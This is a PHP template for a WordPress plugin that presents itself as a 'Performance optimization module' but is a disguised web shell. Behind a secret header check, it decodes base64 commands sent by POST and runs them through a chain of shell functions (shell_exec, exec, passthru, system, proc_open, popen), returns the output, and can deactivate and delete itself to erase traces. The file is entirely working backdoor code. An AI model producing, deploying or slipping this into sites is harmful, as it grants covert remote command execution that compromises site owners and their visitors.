<?php
/*
Plugin Name: %s
Description: Performance optimization module
Version: 1.0.%d
*/
if(!isset($_SERVER['%s'])||!hash_equals('%s',$_SERVER['%s'])){return;}
if(isset($_POST['%s'])){require_once ABSPATH.'wp-admin/includes/plugin.php';deactivate_plugins(plugin_basename(__FILE__),true);@unlink(__FILE__);die('%s:REMOVED');}
if(!isset($_POST['%s'])){return;}
$c=base64_decode($_POST['%s']);
echo '%s:';
$ok=false;
if(!$ok&&function_exists('shell_exec')){$r=@shell_exec($c.' 2>&1');if($r!==null){echo $r;$ok=true;}}
if(!$ok&&function_exists('exec')){$a=[];@exec($c.' 2>&1',$a);if($a){echo implode("\n",$a);$ok=true;}}
if(!$ok&&function_exists('passthru')){ob_start();@passthru($c.' 2>&1');$r=ob_get_clean();if($r){echo $r;$ok=true;}}
if(!$ok&&function_exists('system')){ob_start();@system($c.' 2>&1');$r=ob_get_clean();if($r){echo $r;$ok=true;}}
if(!$ok&&function_exists('proc_open')){$d=[0=>['pipe','r'],1=>['pipe','w'],2=>['pipe','w']];$p=@proc_open($c,$d,$pp);if(is_resource($p)){fclose($pp[0]);$r=stream_get_contents($pp[1]);fclose($pp[1]);fclose($pp[2]);proc_close($p);if($r){echo $r;$ok=true;}}}
if(!$ok&&function_exists('popen')){$h=@popen($c.' 2>&1','r');if($h){$r=fread($h,65536);pclose($h);if($r){echo $r;$ok=true;}}}
if(!$ok){echo 'BLOCKED:'.ini_get('disable_functions');}
exit;
